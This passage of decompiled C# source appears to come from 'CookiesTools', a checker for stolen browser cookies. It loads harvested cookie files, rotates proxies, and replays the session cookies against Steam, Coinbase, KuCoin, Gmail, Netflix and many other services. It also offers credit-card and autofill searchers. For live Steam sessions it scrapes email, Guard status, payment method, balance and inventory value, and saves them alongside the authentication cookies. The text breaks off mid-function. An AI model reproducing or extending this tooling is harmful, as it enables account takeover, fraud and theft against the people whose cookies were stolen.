
using System;
using System.CodeDom.Compiler;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Net;
using System.Security.Authentication;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Forms;
using System.Windows.Input;
using System.Windows.Markup;
using System.Windows.Media;
using System.Windows.Threading;
using Alphaleonis.Win32.Filesystem;
using CookiesTools.Themes;
using CTools;
using CTools.Properties;
using Extreme.Net;
using Ookii.Dialogs.Wpf;

namespace CookiesTools
{
	// Token: 0x02000002 RID: 2
	public partial class MainWindow : Window
	{
		// Token: 0x06000001 RID: 1 RVA: 0x00002418 File Offset: 0x00000618
		public MainWindow()
		{
			this.infa = GetUHI.GetUHII;
			this.checklicence();
			new Uri("pack://application:,,,/Resources/money.ico", UriKind.RelativeOrAbsolute);
			this.InitializeComponent();
		}

		// Token: 0x06000002 RID: 2 RVA: 0x00002660 File Offset: 0x00000860
		public bool IsUserAdministrator()
		{
			bool result = false;
			try
			{
				WindowsIdentity current = WindowsIdentity.GetCurrent();
				WindowsPrincipal windowsPrincipal = new WindowsPrincipal(current);
				result = windowsPrincipal.IsInRole(WindowsBuiltInRole.Administrator);
			}
			catch (UnauthorizedAccessException)
			{
			}
			catch (Exception)
			{
			}
			return result;
		}

		// Token: 0x06000003 RID: 3 RVA: 0x000026B0 File Offset: 0x000008B0
		private void DirectoryCopy(string FromDir, string ToDir)
		{
			if (!Alphaleonis.Win32.Filesystem.Directory.Exists(ToDir))
			{
				Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(ToDir);
			}
			foreach (string text in Alphaleonis.Win32.Filesystem.Directory.GetFiles(FromDir))
			{
				if (!text.Contains(".exe"))
				{
					string destinationPath = ToDir + "\\" + Alphaleonis.Win32.Filesystem.Path.GetFileName(text);
					Alphaleonis.Win32.Filesystem.File.Copy(text, destinationPath, true);
				}
			}
			foreach (string text2 in Alphaleonis.Win32.Filesystem.Directory.GetDirectories(FromDir))
			{
				if (!text2.Contains(".exe"))
				{
					this.DirectoryCopy(text2, ToDir + "\\" + Alphaleonis.Win32.Filesystem.Path.GetFileName(text2));
				}
			}
		}

		// Token: 0x06000004 RID: 4 RVA: 0x00002764 File Offset: 0x00000964
		private string delim(string bal)
		{
			double num = Convert.ToDouble(bal);
			return (num / 100.0).ToString("0.##").Replace(",", ".");
		}

		// Token: 0x06000005 RID: 5 RVA: 0x000027A4 File Offset: 0x000009A4
		private string getBalance(string source)
		{
			source = Convert.ToDouble(source, new NumberFormatInfo
			{
				NumberDecimalSeparator = ".",
				NumberGroupSeparator = ","
			}).ToString("0.##").Replace(",", ".");
			return source;
		}

		// Token: 0x06000006 RID: 6 RVA: 0x000027F8 File Offset: 0x000009F8
		private string getBalance2(string source)
		{
			source = Convert.ToDouble(source, new NumberFormatInfo
			{
				NumberDecimalSeparator = ".",
				NumberGroupSeparator = ","
			}).ToString("0.########").Replace(",", ".");
			return source;
		}

		// Token: 0x06000007 RID: 7 RVA: 0x0000284C File Offset: 0x00000A4C
		private void Button_Click(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowCookiesSearcher windowCookiesSearcher = new WindowCookiesSearcher();
				base.Hide();
				windowCookiesSearcher.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x06000008 RID: 8 RVA: 0x0000287C File Offset: 0x00000A7C
		private void Window_Closed(object sender, EventArgs e)
		{
			if (Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder) && Alphaleonis.Win32.Filesystem.Directory.GetFiles(this.PathToFolder, "*.txt*", SearchOption.AllDirectories).Length == 0)
			{
				Alphaleonis.Win32.Filesystem.Directory.Delete(this.PathToFolder, true);
			}
			this.fileinfo = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", this.fileinfo.Replace("THREADS=" + this.thrcnt.ToString() + ";", "THREADS=" + this.NumThreadsCount.Text + ";").Replace("RECHECK_ERRORS=" + this.errcount.ToString() + ";", "RECHECK_ERRORS=" + this.NumRebrute.Text + ";"));
		}

		// Token: 0x06000009 RID: 9 RVA: 0x00002964 File Offset: 0x00000B64
		private void Button_Click_2(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowAutoFillsSearcher windowAutoFillsSearcher = new WindowAutoFillsSearcher();
				base.Hide();
				windowAutoFillsSearcher.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x0600000A RID: 10 RVA: 0x00002994 File Offset: 0x00000B94
		private void Button_Click_3(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowCreditCardSearcher windowCreditCardSearcher = new WindowCreditCardSearcher();
				base.Hide();
				windowCreditCardSearcher.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x0600000B RID: 11 RVA: 0x000029C4 File Offset: 0x00000BC4
		public static string Pars(string strSource, string strStart, string strEnd, int startPos)
		{
			int length = strStart.Length;
			string result = "";
			int num = strSource.IndexOf(strStart, startPos);
			int num2 = strSource.IndexOf(strEnd, num + length);
			if (num != -1 & num2 != -1)
			{
				result = strSource.Substring(num + length, num2 - (num + length));
			}
			return result;
		}

		// Token: 0x0600000C RID: 12 RVA: 0x00002A18 File Offset: 0x00000C18
		public DateTime UnixTimeToDateTime(long unixtime)
		{
			DateTime result = new DateTime(1970, 1, 1, 0, 0, 0, 0, DateTimeKind.Utc);
			result = result.AddMilliseconds((double)unixtime).ToLocalTime();
			return result;
		}

		// Token: 0x0600000D RID: 13 RVA: 0x00002A50 File Offset: 0x00000C50
		public double ConvertToUnixTimestamp(string date_str)
		{
			DateTime d = DateTime.Parse(date_str, new CultureInfo("ru-RU"));
			DateTime d2 = new DateTime(1970, 1, 1, 0, 0, 0, 0);
			return Math.Floor((d - d2).TotalSeconds);
		}

		// Token: 0x0600000E RID: 14 RVA: 0x00002A98 File Offset: 0x00000C98
		private static string Win1251ToUTF8(string source)
		{
			Encoding encoding = Encoding.GetEncoding("UTF-8");
			Encoding encoding2 = Encoding.GetEncoding("Windows-1251");
			byte[] bytes = encoding2.GetBytes(source);
			byte[] bytes2 = Encoding.Convert(encoding, encoding2, bytes);
			return encoding2.GetString(bytes2);
		}

		// Token: 0x0600000F RID: 15 RVA: 0x00002ADC File Offset: 0x00000CDC
		private string UnicodeToUTF8(string strFrom)
		{
			byte[] bytes = Encoding.Convert(Encoding.Unicode, Encoding.UTF8, Encoding.Unicode.GetBytes(strFrom));
			return Encoding.UTF8.GetString(bytes);
		}

		// Token: 0x06000010 RID: 16 RVA: 0x00002B14 File Offset: 0x00000D14
		public static string GetSha1(string value)
		{
			byte[] bytes = Encoding.ASCII.GetBytes(value);
			byte[] array = new SHA1Managed().ComputeHash(bytes);
			string text = string.Empty;
			foreach (byte b in array)
			{
				text += b.ToString("X2");
			}
			return text;
		}

		// Token: 0x06000011 RID: 17 RVA: 0x00002B74 File Offset: 0x00000D74
		public static string Plus(string a, string b)
		{
			string text = "";
			int num = 0;
			int num2 = Math.Max(a.Length, b.Length);
			if (a.Length < b.Length)
			{
				a = a.PadLeft(num2, '0');
			}
			else if (a.Length > b.Length)
			{
				b = b.PadLeft(num2, '0');
			}
			for (int i = num2 - 1; i >= 0; i--)
			{
				text += ((num + (int)char.GetNumericValue(a[i]) + (int)char.GetNumericValue(b[i])) % 10).ToString();
				num = (num + (int)char.GetNumericValue(a[i]) + (int)char.GetNumericValue(b[i])) / 10;
			}
			return new string(text.Reverse<char>().ToArray<char>());
		}

		// Token: 0x06000012 RID: 18 RVA: 0x00002C54 File Offset: 0x00000E54
		private static string RndStr(int letters)
		{
			StringBuilder stringBuilder = new StringBuilder(letters);
			string text = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
			for (int i = 0; i < letters; i++)
			{
				stringBuilder.Append(text[MainWindow.Random2.Next(text.Length)]);
			}
			return stringBuilder.ToString();
		}

		// Token: 0x06000013 RID: 19 RVA: 0x00002CA4 File Offset: 0x00000EA4
		public static string CreateMD5(string input)
		{
			string result;
			using (MD5 md = MD5.Create())
			{
				byte[] bytes = Encoding.ASCII.GetBytes(input);
				byte[] array = md.ComputeHash(bytes);
				StringBuilder stringBuilder = new StringBuilder();
				for (int i = 0; i < array.Length; i++)
				{
					stringBuilder.Append(array[i].ToString("x2"));
				}
				result = stringBuilder.ToString();
			}
			return result;
		}

		// Token: 0x06000014 RID: 20 RVA: 0x00002D24 File Offset: 0x00000F24
		private void DomainObrabotka(string rez, string link)
		{
			try
			{
				if (rez == "false")
				{
					this.remainsCounter--;
				}
				if (rez == "true")
				{
					this.remainsCounter--;
				}
				base.Dispatcher.Invoke(new MethodInvoker(delegate()
				{
					System.Windows.Controls.ProgressBar progressBar = this.progressBar1;
					double value = progressBar.Value;
					progressBar.Value = value + 1.0;
					this.check_steam.Content = "Steam: " + this.steamCounter.ToString();
					this.check_roblox.Content = "Roblox: " + this.robloxCounter.ToString();
					this.check_humble.Content = "HumbleBundle: " + this.humbleCounter.ToString();
					this.check_freebtc.Content = "Freebitco.in: " + this.freebtcCounter.ToString();
					this.check_coinbase.Content = "Coinbase: " + this.coinbaseCounter.ToString();
					this.check_hitbtc.Content = "HitBTC: " + this.hitbtcCounter.ToString();
					this.check_kucoin.Content = "KuCoin: " + this.kucoinCounter.ToString();
					this.check_kryptex.Content = "Kryptex: " + this.kryptexCounter.ToString();
					this.check_poloniex.Content = "Poloniex: " + this.poloniexCounter.ToString();
					this.check_netflix.Content = "Netflix: " + this.netflixCounter.ToString();
					this.check_wordpress.Content = "WordPress: " + this.wordpressCounter.ToString();
					this.check_pathofexile.Content = "PathOfExile: " + this.poeCounter.ToString();
					this.check_psn.Content = "PSN: " + this.psnCounter.ToString();
					this.check_yt.Content = "YouTube: " + this.youtubeCounter.ToString();
					this.check_twitch.Content = "Twitch: " + this.twitchCounter.ToString();
					this.check_tiktok.Content = "TikTok: " + this.tiktokCounter.ToString();
					this.check_insta.Content = "Instagram: " + this.instagramCounter.ToString();
					this.check_twitter.Content = "Twitter: " + this.twitterCounter.ToString();
					this.check_fb.Content = "*Facebook: " + this.facebookCounter.ToString();
					this.check_amazon.Content = "Amazon: " + this.amazonCounter.ToString();
					this.check_genshin.Content = "Genshin: " + this.genshinCounter.ToString();
					this.check_tarkov.Content = "*Tarkov: " + this.tarkovCounter.ToString();
					this.check_rambler.Content = "Rambler.ru: " + this.ramblerCounter.ToString();
					this.check_gpay.Content = "*GooglePay: " + this.gpayCounter.ToString();
					this.check_yahoo.Content = "*Yahoo: " + this.yahooCounter.ToString();
					this.check_gmail.Content = "*Gmail: " + this.gmailCounter.ToString();
					this.check_ig.Content = "Instant-Gaming: " + this.igCounter.ToString();
					this.check_funpay.Content = "FunPay: " + this.funpayCounter.ToString();
					this.check_buff.Content = "BUFF163: " + this.buffCounter.ToString();
					if (!this.rus)
					{
						this.Statistics.Header = string.Concat(new string[]
						{
							"FILES: ",
							this.filesCounter.ToString(),
							"   REMAINS: ",
							this.remainsCounter.ToString(),
							"   COOKIES: ",
							this.cookiesCounter.ToString(),
							"   GOOD: ",
							this.valideCounter.ToString(),
							"   ERROR: ",
							this.errorCounter.ToString(),
							"   PROXY: ",
							this.proxyList.Count.ToString()
						});
					}
					else
					{
						this.Statistics.Header = string.Concat(new string[]
						{
							"ФАЙЛОВ: ",
							this.filesCounter.ToString(),
							"   ОСТАЛОСЬ: ",
							this.remainsCounter.ToString(),
							"   КУКИ: ",
							this.cookiesCounter.ToString(),
							"   ВАЛИД: ",
							this.valideCounter.ToString(),
							"   ОШИБОК: ",
							this.errorCounter.ToString(),
							"   ПРОКСИ: ",
							this.proxyList.Count.ToString()
						});
					}
					if (this.sourceList.Count == 0 && this.remainsCounter == 0)
					{
						this.stop_button_Click(null, null);
					}
				}), Array.Empty<object>());
			}
			catch (Exception)
			{
			}
		}

		// Token: 0x06000015 RID: 21 RVA: 0x00002D9C File Offset: 0x00000F9C
		private void CheckerDomain()
		{
			try
			{
				if (this.soft)
				{
					for (;;)
					{
						if (!this.stop)
						{
							goto IL_687;
						}
						bool flag = false;
						IL_12:
						if (!flag)
						{
							break;
						}
						string text = string.Empty;
						string proxy = string.Empty;
						string text2 = string.Empty;
						string folder = string.Empty;
						string text3 = string.Empty;
						string foldercopy = string.Empty;
						lock (this)
						{
							text = this.sourceList[0];
							Alphaleonis.Win32.Filesystem.Path.GetDirectoryName(text);
							text3 = Alphaleonis.Win32.Filesystem.Path.GetFileName(text);
							text2 = MainWindow.Pars(text, this.selpath, text3, 0);
							folder = MainWindow.Pars(text2, "\\", "\\", 0);
							foldercopy = this.selpath + text2;
							this.sourceList.RemoveAt(0);
						}
						string rez = string.Empty;
						if (this.proxyList.Count > 0)
						{
							proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
							if (this.proxytyp == 0)
							{
								MainWindow.GT = MainWindow.GetType.NONE;
							}
							if (this.proxytyp == 1)
							{
								MainWindow.GT = MainWindow.GetType.HTTP;
							}
							if (this.proxytyp == 2)
							{
								MainWindow.GT = MainWindow.GetType.SOCKS4;
							}
							if (this.proxytyp == 3)
							{
								MainWindow.GT = MainWindow.GetType.SOCKS5;
							}
						}
						else
						{
							MainWindow.GT = MainWindow.GetType.NONE;
						}
						if (this.soft)
						{
							this.ck = true;
						}
						else
						{
							this.ck = false;
						}
						if (!this.ck)
						{
							continue;
						}
						for (int i = 0; i < this.srvforcheck.Count; i++)
						{
							if (this.srvforcheck[i] == "1")
							{
								rez = this.SteamChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "2")
							{
								rez = this.RobloxChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "3")
							{
								rez = this.HumblebundleChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "6")
							{
								rez = this.FreeBTCChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "7")
							{
								rez = this.CoinbaseChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "8")
							{
								rez = this.HitBTCChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "9")
							{
								rez = this.KuCoinChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "10")
							{
								rez = this.KryptexChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "11")
							{
								rez = this.PoloniexChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "12")
							{
								rez = this.YoutubeChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "13")
							{
								rez = this.TwitchChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "14")
							{
								rez = this.TikTokChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "15")
							{
								rez = this.InstagramChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "16")
							{
								rez = this.TwitterChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "17")
							{
								rez = this.FacebookChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "18")
							{
								rez = this.NetflixChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "19")
							{
								rez = this.AmazonChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "20")
							{
								rez = this.WordPressChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "21")
							{
								rez = this.PathofexileChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "22")
							{
								rez = this.PSNChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "24")
							{
								rez = this.GenshinChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "25")
							{
								rez = this.TarkovChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "27")
							{
								rez = this.RamblerChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "28")
							{
								rez = this.GpayChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "29")
							{
								rez = this.YahooChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "30")
							{
								rez = this.GmailChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "33")
							{
								rez = this.InstantGamingChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "34")
							{
								rez = this.FunpayChecker(text, proxy, folder, text3, foldercopy, text2);
							}
							if (this.srvforcheck[i] == "35")
							{
								rez = this.BuffChecker(text, proxy, folder, text3, foldercopy, text2);
							}
						}
						lock (this)
						{
							this.DomainObrabotka(rez, text);
							continue;
						}
						IL_687:
						flag = (this.sourceList.Count >= 0);
						goto IL_12;
					}
				}
			}
			catch (Exception)
			{
			}
		}

		// Token: 0x06000016 RID: 22 RVA: 0x000034A4 File Offset: 0x000016A4
		private static int bin_to_dec(string a)
		{
			double num = 0.0;
			for (double num2 = (double)(a.Length - 1); num2 >= 0.0; num2 -= 1.0)
			{
				num += Convert.ToDouble(a.Substring((int)Convert.ToInt16(num2), 1)) * Math.Pow(2.0, num2);
			}
			return Convert.ToInt32(num);
		}

		// Token: 0x06000017 RID: 23 RVA: 0x00003514 File Offset: 0x00001714
		private static string dec_to_bin(int a)
		{
			string text = "";
			while (a != 0)
			{
				text = Convert.ToInt16(a % 2).ToString() + text;
				a /= 2;
			}
			return text;
		}

		// Token: 0x06000018 RID: 24 RVA: 0x00003550 File Offset: 0x00001750
		private string SteamChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] array4 = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							array4 = (from x in array4
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.AllowAutoRedirect = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.AddHeader("Accept", "*/*");
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 YaBrowser/21.11.3.940 Yowser/2.5 Safari/537.36";
						}
						string text = string.Empty;
						string text2 = string.Empty;
						string text3 = string.Empty;
						string text4 = string.Empty;
						string text5 = string.Empty;
						string text6 = string.Empty;
						if (this.soft)
						{
							foreach (string text7 in array4)
							{
								try
								{
									if (text7.Contains("\t") && text7.Contains(".") && text7.Contains("/") && (text7.Split(new char[]
									{
										'\t'
									})[0].Contains("steamcommunity.com") || text7.Split(new char[]
									{
										'\t'
									})[0].Contains("steampowered.com")))
									{
										text = string.Concat(new string[]
										{
											text,
											text7.Split(new char[]
											{
												'\t'
											})[5],
											" ",
											text7.Split(new char[]
											{
												'\t'
											})[6],
											" \r\n"
										});
										if (MainWindow.steam_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text2 = string.Concat(new string[]
											{
												text2,
												text7.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text2 = string.Concat(new string[]
											{
												text2,
												text7.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text7.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (text.Contains("steamRememberLogin") && text.Contains("steamMachineAuth"))
						{
							text4 = MainWindow.Pars(text, "steamRememberLogin ", " ", 0);
							text6 = MainWindow.Pars(" " + text4, " ", "%7C%7", 0);
							text5 = MainWindow.Pars(text, "steamMachineAuth" + text6 + " ", " ", 0);
							httpRequest.Cookies.Add("steamRememberLogin", text4);
							httpRequest.Cookies.Add("steamMachineAuth" + text6, text5);
						}
						if (httpRequest.Cookies.Count <= 0)
						{
							result = "false";
							break;
						}
						text4 = "Name: steamRememberLogin   Value: " + text4;
						text5 = "Name: steamMachineAuth" + text6 + "   Value: " + text5;
						text3 = text4 + "\r\n" + text5;
						string text8 = httpRequest.Get("https://store.steampowered.com/account", null).ToString();
						if (text8.Contains("javascript:Logout();"))
						{
							string text9 = this.resfold + "\\Steam";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9);
							}
							string text10 = MainWindow.Pars(text8, "href=\"javascript:Logout();\">", "/span>", 0);
							text10 = MainWindow.Pars(text10, ">", "<", 0);
							string text11 = MainWindow.Pars(text8, "<div class=\"playerAvatar", "<img", 0);
							text11 = MainWindow.Pars(text8, "<a href=\"", "\">", 0);
							string balance = string.Empty;
							if (text8.Contains("unlock_form") || text8.Contains("requestrecovery"))
							{
								balance = MainWindow.Pars(text8, "href=\"https://store.steampowered.com/account/store_transactions/\">", "<", 0);
								balance = balance.Replace("\\", "").Replace("|", "").Replace("/", "").Replace(":", "").Replace("*", "").Replace("?", "").Replace("\"", "").Replace("<", "").Replace(">", "");
								if (balance == "")
								{
									balance = "Error check";
								}
								Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\FamilyPin.txt", string.Concat(new string[]
								{
									link,
									"\r\nLogin: ",
									text10,
									"\r\nProfile: ",
									text11,
									"\r\nBalance: ",
									balance,
									"\r\n-----Cookies for AUTH Steam-----\r\n",
									text3,
									"\r\n---------------------------\r\n",
									text2,
									"---------------------------\r\n\r\n"
								}));
							}
							else
							{
								string text12 = MainWindow.Pars(text8, "<td class=\"cached_payment_method_name cached_payment_method_exists\">", "<span", 0);
								text12 += MainWindow.Pars(text8, "<span class=\"cached_payment_method_description\">", "</span>", 0);
								if (text12 == "")
								{
									text12 = "NoPaymentsMethod";
								}
								string text13 = MainWindow.Pars(text8, "<div class=\"account_data_field\">", "</div>", 0).Trim();
								if (text13 == "")
								{
									text13 = "Error check";
								}
								string text14 = MainWindow.Pars(text8, "</span> <span class=\"account_data_field\">", "</span>", 0);
								if (text14 == "")
								{
									text14 = "Error check";
								}
								string a = "false";
								string a2 = "false";
								string a3 = "false";
								if (text8.Contains("account/sg_poor.png"))
								{
									a = "true";
								}
								if (text8.Contains("account/sg_fair.png"))
								{
									a2 = "true";
								}
								if (text8.Contains("account/sg_good.png"))
								{
									a3 = "true";
								}
								text8 = httpRequest.Get("https://store.steampowered.com/steamaccount/addfunds", null).ToString();
								balance = MainWindow.Pars(text8, "<div class=\"accountData price\">", "</div>", 0);
								balance = balance.Replace("\\", "").Replace("|", "").Replace("/", "").Replace(":", "").Replace("*", "").Replace("?", "").Replace("\"", "").Replace("<", "").Replace(">", "");
								text8 = httpRequest.Get(text11 + "inventory", null).ToString();
								string[] array6 = text8.Substrings("<span class=\"games_list_tab_name\">", "</span>", StringComparison.Ordinal);
								string[] array7 = text8.Substrings("<span class=\"games_list_tab_number\">", "</span>", StringComparison.Ordinal);
								string invent = string.Empty;
								string invp = string.Empty;
								string invp2 = string.Empty;
								string invp3 = string.Empty;
								string invp4 = string.Empty;
								if (array6.Length != 0)
								{
									for (int j = 0; j < array6.Length; j++)
									{
										invent = string.Concat(new string[]
										{
											invent,
											array6[j],
											" ",
											array7[j],
											"\r\n"
										});
									}
									if (invent.Contains("Counter-Strike: Global Offensive"))
									{
										text8 = httpRequest.Get("https://csgo.backpack.tf/_inventory/" + text6 + "?time=&source=steam&fallback=true", null).ToString();
										if (text8.Contains("\"backpack_value\":"))
										{
											invp = MainWindow.Pars(text8, "\"backpack_value\":", ",", 0);
											if (invp == "0")
											{
												invp = "$0.00";
											}
											else
											{
												invp = "$" + double.Parse(invp, NumberStyles.Float, CultureInfo.InvariantCulture).ToString("0.00").Replace(",", ".");
											}
										}
										else
										{
											invp = "$0.00";
										}
									}
									else
									{
										invp = "No info";
									}
									if (invent.Contains("Team Fortress 2"))
									{
										text8 = httpRequest.Get("https://backpack.tf/_inventory/" + text6 + "?time=&source=steam&fallback=true", null).ToString();
										if (text8.Contains("\"backpack_value\":"))
										{
											invp2 = MainWindow.Pars(text8, "\"backpack_value\":", ",", 0);
											if (invp2 == "0")
											{
												invp2 = "$0.00";
											}
											else
											{
												invp2 = "$" + double.Parse(invp2, NumberStyles.Float, CultureInfo.InvariantCulture).ToString("0.00").Replace(",", ".");
											}
										}
										else
										{
											invp2 = "$0.00";
										}
									}
									else
									{
										invp2 = "No info";
									}
									if (invent.Contains("Dota 2"))
									{
										text8 = httpRequest.Get("https://dota2.backpack.tf/_inventory/" + text6 + "?time=&source=steam&fallback=true", null).ToString();
										if (text8.Contains("\"backpack_value\":"))
										{
											invp3 = MainWindow.Pars(text8, "\"backpack_value\":", ",", 0);
											if (invp3 == "0")
											{
												invp3 = "$0.00";
											}
											else
											{
												invp3 = "$" + double.Parse(invp3, NumberStyles.Float, CultureInfo.InvariantCulture).ToString("0.00").Replace(",", ".");
											}
										}
										else
										{
											invp3 = "$0.00";
										}
									}
									else
									{
										invp3 = "No info";
									}
									if (invent.Contains("Rust"))
									{
										text8 = httpRequest.Get("https://api.rustinventory.com/inventory?id=" + text6, null).ToString();
										if (text8.Contains("\"value\":"))
										{
											string text15 = MainWindow.Pars(text8, "\"value\":", ",", 0);
											double.Parse(text15);
											invp4 = "$" + text15.Replace(",", ".");
										}
										else
										{
											invp4 = "$0.00";
										}
									}
									else
									{
										invp4 = "No info";
									}
									if (this.soft)
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Inventory.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Inventory\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Inventory\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text9,
											"\\Inventory\\",
											text6,
											".txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
